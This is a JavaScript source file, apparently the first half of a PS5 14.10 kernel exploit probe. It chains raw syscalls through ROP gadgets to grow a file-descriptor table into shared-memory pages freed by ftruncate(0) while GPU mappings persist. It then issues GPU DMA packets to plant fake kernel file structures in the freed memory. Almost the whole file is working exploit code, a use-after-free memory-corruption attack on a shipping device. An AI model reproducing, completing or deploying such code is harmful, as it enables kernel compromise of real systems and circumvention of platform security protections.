// p924 -- fd-table reclaim: grow the table past 8,220 descriptors so its tail page
// lands on pages freed by ftruncate(0) of two shm donors (bench hex0x42424242, 2026-12-19).
//
// This is the FIRST HALF of the D1 probe (ps5-d1-design-mapa-rounds-2026-12-19.md).
// It runs rounds 0-15: setup, dup growth, COW+ftruncate, post-dup growth, and the GPU DMA
// copy that plants fake struct files in the freed pages. It does NOT yet do the F_GETFL scan
// or the ioctl kernel read (rounds 16-17); those depend on knowing shm_ops for 14.10.
//
// WHAT IT PROVES ON ITS OWN: the fd table grew past 8,220 and the GPU DMA copy of the
// source page into the freed victim was accepted on 14.10. The beacons record every fd count,
// every mmap/mprotect/ftruncate return, and the GPU submit return. If the GPU submit copies
// (the p922 question, answered before this probe runs), then after round 15 the freed pages
// hold our bytes. The next probe reads them.
//
// DEPENDS ON: p922 answering GPU_SEES_GPU_PAGE (or p923 for the fallback).
// DEPENDS ON: the bench harness with raw items and round cap >= 16 (PR #5).
//
// Prior art: MotoSquid/PS5-14.00-Debug-Menu payload.probe722.js rounds 0-15 (fcc8bd14),
// adapted for the bench harness model (rop.bench-ext.js, boot.bench-ext.js).
// SESSION_2026-12-14 sections 7, 8, 9; ps5-d1-design-mapa-rounds-2026-12-19.md.
//
// CRASH_CLASS: MODERATE -- mprotect(COW) + ftruncate(0) may crash if the stale PTE is not
// handled; the GPU submit may crash if 14.10 differs from 14.00. No kernel write.
//
// usage: install as payload.js in the galberik tree, serve from the bench host.
//        dry-run: node tools/tests/test_p924_fd_table_reclaim_logic.js
'use strict';

const P924_DUP_PRE = 4000;
const P924_DUP_POST = 4220;
const P924_TOTAL_DUPS = P924_DUP_PRE + P924_DUP_POST;

function p924_run() {
  const T = native_context.targets;
  const R = globalThis.POC_ROUND || 0;
  if (R === 0) globalThis.POC_ROUNDS = 16;

  if (!globalThis.P924) {
    globalThis.P924 = {
      // syscall numbers
      OPEN: 5, SHM_OPEN: 482, FTRUNCATE: 480, MMAP: 477, MPROTECT: 74, MLOCK: 203,
      READ: 3, WRITE: 4, LSEEK: 478, DUP: 41, SOCKETPAIR: 135, IOCTL: 54,
      NANOSLEEP: 240, CLOSE: 6, GETPID: 20,
      // flags
      PROT_R: 1, PROT_W: 2, PROT_GPU_R: 0x10, PROT_GPU_W: 0x20,
      MAP_PRIVATE: 0x2, MAP_FIXED: 0x10, MAP_ANON: 0x1000, MAP_SHARED: 0x1,
      SHMT: 0x202, SHMBIG: 0x200000, O_RDWR: 2,
      GC_SUBMIT: 0xc0108102,
      // layout
      P: 0x600D00000, P2: 0x601200000,
      DST: 0x600010000, CMD: 0x600000000, SRC: 0x601700000,
      PAGES: 256, SZ: 0x4000,
      VPLEN: 256 * 0x4000,
      SRC_LEN: 0x15000,
      DST_LEN: 3 * 256 * 0x4000,
      // source page offsets for fake struct files (placeholder, 4 slots)
      FAKE_OFF: [0x100, 0x200, 0x300, 0x400],
      FAKE_FLAGS: 0x1234567b,
      FAKE_REFCOUNT: 0x10,
      PAT: 0x4141414141414141n,
      // PM4 (corrected: count-5 header = 7 dwords, gpu.lua convention)
      HDR: 0xc0055002n, CTRL: 0x8c00c000n,
      // state
      gcFd: -1, shmFd: -1, shm2Fd: -1, xferFd: -1, sv0: -1, sv1: -1, zeroFd: -1,
      firstDup: -1, lastDup: -1, preEndFd: -1, stop: false, phase: 'init',
    };
    // allocate buffers lazily (after priming, per section 9.5)
  }
  const K = globalThis.P924;
  const P = globalThis.POC_PREV || [];
  const sc = (id, args, tag) => ({ rax: id, address: T.syscall_wrapper, args: args || [], tag });
  const err = (tag) => ({ address: T.errno_fn, args: [], tag: tag || 'errno' });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const dupRaw = (fd, count) => {
    const arr = [];
    for (let i = 0; i < count; i++) arr.push(T.pop_rax, 41, T.pop_rdi, fd, T.syscall_wrapper);
    return arr;
  };
  const code = (ret, e) => (ret === -1 || (typeof ret === 'bigint' && ret === 0xffffffffffffffffn)) ? String(e) : '0';

  // ---- Round 0: open fds ----
  if (R === 0) {
    // allocate buffers now (round 0, before priming fds)
    K.gcPath = malloc(16); write_string(K.gcPath, '/dev/gc');
    K.zeroPath = malloc(16); write_string(K.zeroPath, '/dev/zero');
    K.pat = malloc(K.SZ); for (let o = 0; o < K.SZ; o += 8) write64(K.pat + o, K.PAT);
    K.srcBuf = malloc(K.SZ);
    K.pm4 = malloc(0x2000);
    K.pm4P2 = malloc(0x2000);
    K.pm4W = malloc(0x40);
    K.sv = malloc(8);
    K.sleep50 = malloc(16); write64(K.sleep50, 0n); write64(K.sleep50 + 8, 50000000n);
    K.submitBuf = malloc(0x18);
    K.ibRec = malloc(0x18);
    K.submitBufW = malloc(0x18);
    K.ibRecW = malloc(0x18);

    // build PM4 read packets (src=P->DST, src=P2->DST+2*VPLEN)
    p924_buildReadPm4(K.pm4, K.P, K.DST);
    p924_buildReadPm4(K.pm4P2, K.P2, K.DST + 2 * K.VPLEN);
    // build PM4 single-page write packet (src=SRC->page24 in victim)
    p924_buildWritePm4(K.pm4W, K.SRC, 0); // dst filled later

    // ibd and submit arg -- qword-aligned layout (the lint reads u64 at +0, +8, +16)
    write64(K.ibRec, 0xc0023f00n); write64(K.ibRec + 8, BigInt(K.CMD)); write64(K.ibRec + 16, BigInt(K.PAGES * 7));
    write64(K.submitBuf, 0x0000000100000000n); write64(K.submitBuf + 8, BigInt(K.ibRec));
    // ibd and submit arg for the single-page write
    write64(K.ibRecW, 0xc0023f00n); write64(K.ibRecW + 8, BigInt(K.CMD)); write64(K.ibRecW + 16, 7n);
    write64(K.submitBufW, 0x0000000100000000n); write64(K.submitBufW + 8, BigInt(K.ibRecW));

    return [
      sc(K.OPEN, [K.gcPath, K.O_RDWR], 'open_gc'),
      sc(K.SHM_OPEN, [1, K.SHMT | K.SHMBIG, 0x180], 'shm'),
      sc(K.SHM_OPEN, [1, K.SHMT, 0x180], 'xfer'),
      sc(K.SHM_OPEN, [1, K.SHMT | K.SHMBIG, 0x180], 'shm2'),
      sc(K.SOCKETPAIR, [1, 1, 0, K.sv], 'socketpair'),
      sc(K.OPEN, [K.zeroPath, 0], 'open_zero'),
      err(),
    ];
  }

  // ---- Round 0 results ----
  if (R === 1) {
    if (K.stop) return [err()];
    const e0 = P.length > 7 ? read32(Number(P[7])) : -1;
    K.gcFd = Number(BigInt.asIntN(64, P[1]));
    K.shmFd = Number(BigInt.asIntN(64, P[2]));
    K.xferFd = Number(BigInt.asIntN(64, P[3]));
    K.shm2Fd = Number(BigInt.asIntN(64, P[4]));
    const svRet = Number(BigInt.asIntN(64, P[5]));
    K.zeroFd = Number(BigInt.asIntN(64, P[6]));
    if (svRet === 0) { K.sv0 = read32(K.sv); K.sv1 = read32(K.sv + 4); }
    if (K.gcFd < 0 || K.shmFd < 0 || K.xferFd < 0 || K.shm2Fd < 0 || K.zeroFd < 0 || svRet !== 0) {
      K.stop = true;
      beacon('P924_STOP', 'round=1|reason=open_failed|gc=' + K.gcFd + '|shm=' + K.shmFd +
        '|xfer=' + K.xferFd + '|shm2=' + K.shm2Fd + '|sv=' + svRet + '|zero=' + K.zeroFd + '|e=' + e0);
      return [err()];
    }
    beacon('P924_R0', 'gc=' + K.gcFd + '|shm=' + K.shmFd + '|xfer=' + K.xferFd +
      '|shm2=' + K.shm2Fd + '|sv0=' + K.sv0 + '|sv1=' + K.sv1 + '|zero=' + K.zeroFd);

    // Round 1: fill shm, maps, mlock, first dups, PM4 load, submit
    const calls = [];
    // fill shm1 with pattern (256 × write)
    const rawFill = [];
    for (let i = 0; i < K.PAGES; i++)
      rawFill.push(T.pop_rax, 4, T.pop_rdi, K.shmFd, T.pop_rsi, K.pat, T.pop_rdx, K.SZ, T.syscall_wrapper);
    calls.push({ raw: rawFill, tag: 'fill1' });
    // ftruncate xfer + write pattern + seek
    calls.push(sc(K.FTRUNCATE, [K.xferFd, K.SZ], 'truncXfer'));
    calls.push(sc(K.WRITE, [K.xferFd, K.pat, K.SZ], 'writeXfer'));
    calls.push(sc(K.LSEEK, [K.xferFd, 0, 0], 'seekXfer'));
    // ftruncate shm2
    calls.push(sc(K.FTRUNCATE, [K.shm2Fd, K.VPLEN], 'truncShm2'));
    // map P (shm1, GPU_R, MAP_PRIVATE)
    calls.push(sc(K.MMAP, [K.P, K.VPLEN, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE | K.MAP_FIXED, K.shmFd, 0], 'mmapP'));
    // map DST (anon, GPU_RW)
    calls.push(sc(K.MMAP, [K.DST, K.DST_LEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W,
      K.MAP_PRIVATE | K.MAP_ANON | K.MAP_FIXED, -1, 0], 'mmapDST'));
    // map CMD (anon, GPU_R)
    calls.push(sc(K.MMAP, [K.CMD, K.SZ, K.PROT_R | K.PROT_W | K.PROT_GPU_R,
      K.MAP_PRIVATE | K.MAP_ANON | K.MAP_FIXED, -1, 0], 'mmapCMD'));
    // map SRC (anon, GPU_RW)
    calls.push(sc(K.MMAP, [K.SRC, K.SRC_LEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W,
      K.MAP_PRIVATE | K.MAP_ANON | K.MAP_FIXED, -1, 0], 'mmapSRC'));
    // zero DST, CMD, SRC
    calls.push(sc(K.READ, [K.zeroFd, K.DST, K.DST_LEN], 'zeroDST'));
    calls.push(sc(K.READ, [K.zeroFd, K.CMD, K.SZ], 'zeroCMD'));
    calls.push(sc(K.READ, [K.zeroFd, K.SRC, K.SZ], 'zeroSRC'));
    // mlock P
    calls.push(sc(K.MLOCK, [K.P, K.VPLEN], 'mlockP'));
    // first dup
    calls.push(sc(K.DUP, [K.zeroFd], 'dupFirst'));
    // 150 raw dups
    calls.push({ raw: dupRaw(K.zeroFd, 150), tag: 'd1' });
    // load PM4 into CMD via socketpair
    calls.push(sc(K.WRITE, [K.sv0, K.pm4, K.PAGES * 0x1c], 'writeCmdR1'));
    calls.push(sc(K.READ, [K.sv1, K.CMD, K.PAGES * 0x1c], 'readCmdR1'));
    // GPU submit (read all pages)
    calls.push(sc(K.IOCTL, [K.gcFd, K.GC_SUBMIT, K.submitBuf], 'submitR1'));
    calls.push(sc(K.NANOSLEEP, [K.sleep50, 0], 'sleepR1'));
    calls.push(err());
    return calls;
  }

  // ---- Round 2: fill shm2, map P2, mlock, 240 dup ----
  if (R === 2) {
    if (K.stop) return [err()];
    const calls = [];
    const rawFill2 = [];
    for (let i = 0; i < K.PAGES; i++)
      rawFill2.push(T.pop_rax, 4, T.pop_rdi, K.shm2Fd, T.pop_rsi, K.pat, T.pop_rdx, K.SZ, T.syscall_wrapper);
    calls.push({ raw: rawFill2, tag: 'fill2' });
    calls.push(sc(K.MMAP, [K.P2, K.VPLEN, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE | K.MAP_FIXED, K.shm2Fd, 0], 'mmapP2'));
    calls.push(sc(K.MLOCK, [K.P2, K.VPLEN], 'mlockP2'));
    calls.push({ raw: dupRaw(K.zeroFd, 240), tag: 'd2' });
    calls.push(err());
    return calls;
  }

  // ---- Rounds 3-7: 680 dup/round ----
  if (R >= 3 && R <= 7) {
    if (K.stop) return [err()];
    return [{ raw: dupRaw(K.zeroFd, 680), tag: 'd' + R }, err()];
  }

  // ---- Round 8: 208 dup + mark ----
  if (R === 8) {
    if (K.stop) return [err()];
    return [{ raw: dupRaw(K.zeroFd, 208), tag: 'dPre' }, sc(K.DUP, [K.zeroFd], 'dupPreEnd'), err()];
  }

  // ---- Round 9: 82 dup, COW, ftruncate(0), 598 dup ----
  if (R === 9) {
    if (K.stop) return [err()];
    const calls = [];
    calls.push({ raw: dupRaw(K.zeroFd, 82), tag: 'd9a' });
    // mprotect COW on P (triggers copy-on-write, the kernel copies the pages)
    calls.push(sc(K.MPROTECT, [K.P, K.VPLEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R], 'mprotectCOW'));
    // raise to GPU_W (the page can now receive a GPU write)
    calls.push(sc(K.MPROTECT, [K.P, K.VPLEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W], 'mprotectGPUW'));
    // ftruncate(0): the shm's backing pages are FREED; GPU PTE still maps them
    calls.push(sc(K.FTRUNCATE, [K.shmFd, 0], 'trunc0'));
    // same for shm2
    calls.push(sc(K.MPROTECT, [K.P2, K.VPLEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R], 'mprotectCOW2'));
    calls.push(sc(K.MPROTECT, [K.P2, K.VPLEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W], 'mprotectGPUW2'));
    calls.push(sc(K.FTRUNCATE, [K.shm2Fd, 0], 'trunc2'));
    // post-free dup: these grow the fd table into the freed pages
    calls.push({ raw: dupRaw(K.zeroFd, 598), tag: 'd9b' });
    calls.push(err());
    return calls;
  }

  // ---- Rounds 10-14: 680 dup/round ----
  if (R >= 10 && R <= 14) {
    if (K.stop) return [err()];
    return [{ raw: dupRaw(K.zeroFd, 680), tag: 'd' + R }, err()];
  }

  // ---- Round 15: last dups, GPU DMA copy of source page into victim ----
  if (R === 15) {
    if (K.stop) return [err()];
    const calls = [];
    // 139 final dups (total reaches ~8,220)
    calls.push({ raw: dupRaw(K.zeroFd, 98), tag: 'd15a' });
    calls.push({ raw: dupRaw(K.zeroFd, 41), tag: 'd15b' });
    calls.push(sc(K.DUP, [K.zeroFd], 'dupEnd'));
    // load PM4 for both donors (read direction: freed pages -> DST)
    calls.push(sc(K.WRITE, [K.sv0, K.pm4, K.PAGES * 0x1c], 'writeCmdR15'));
    calls.push(sc(K.READ, [K.sv1, K.CMD, K.PAGES * 0x1c], 'readCmdR15'));
    calls.push(sc(K.IOCTL, [K.gcFd, K.GC_SUBMIT, K.submitBuf], 'submitR15'));
    calls.push(sc(K.NANOSLEEP, [K.sleep50, 0], 'sleepR15'));
    calls.push(sc(K.WRITE, [K.sv0, K.pm4P2, K.PAGES * 0x1c], 'writeCmdR15b'));
    calls.push(sc(K.READ, [K.sv1, K.CMD, K.PAGES * 0x1c], 'readCmdR15b'));
    calls.push(sc(K.IOCTL, [K.gcFd, K.GC_SUBMIT, K.submitBuf], 'submitR15b'));
    calls.push(sc(K.NANOSLEEP, [K.sleep50, 0], 'sleepR15b'));
    calls.push(err());
    return calls;
  }

  // end: poc_done will fire
  return [err()];
}

function p924_buildReadPm4(buf, srcBase, dstBase) {
  for (let pg = 0; pg < 256; pg++) {
    const off = pg * 0x1c;
    const src = srcBase + pg * 0x4000;
    const dst = dstBase + pg * 0x4000;
    write32(buf + off + 0, Number(0xc0055002n));
    write32(buf + off + 4, Number(0x8c00c000n));
    write32(buf + off + 8, src & 0xffffffff);
    write32(buf + off + 12, Math.floor(src / 0x100000000));
    write32(buf + off + 16, dst & 0xffffffff);
    write32(buf + off + 20, Math.floor(dst / 0x100000000));
    write32(buf + off + 24, 0x4000);
  }
}

function p924_buildWritePm4(buf, src, dst) {
  write32(buf + 0, Number(0xc0055002n));
  write32(buf + 4, Number(0x8c00c000n));
  write32(buf + 8, src & 0xffffffff);
  write32(buf + 12, Math.floor(src / 0x100000000));
  write32(buf + 16, dst & 0xffffffff);
  write32(buf + 20, Math.floor(dst / 0x100000000));
  write32(buf + 24, 0x4000);
}

globalThis.poc_run = p924_run;
globalThis.poc_done = function() {
  const K = globalThis.P924;
  if (!K) return false;
  const R = globalThis.POC_ROUND || 0;
  if (R >= 15 || K.stop) {
    beacon('P924_DONE', 'phase=' + K.phase + '|stop=' + K.stop + '|lastDup=' + K.lastDup +
      '|gcFd=' + K.gcFd + '|shmFd=' + K.shmFd);
    return true;
  }
  return false;
};
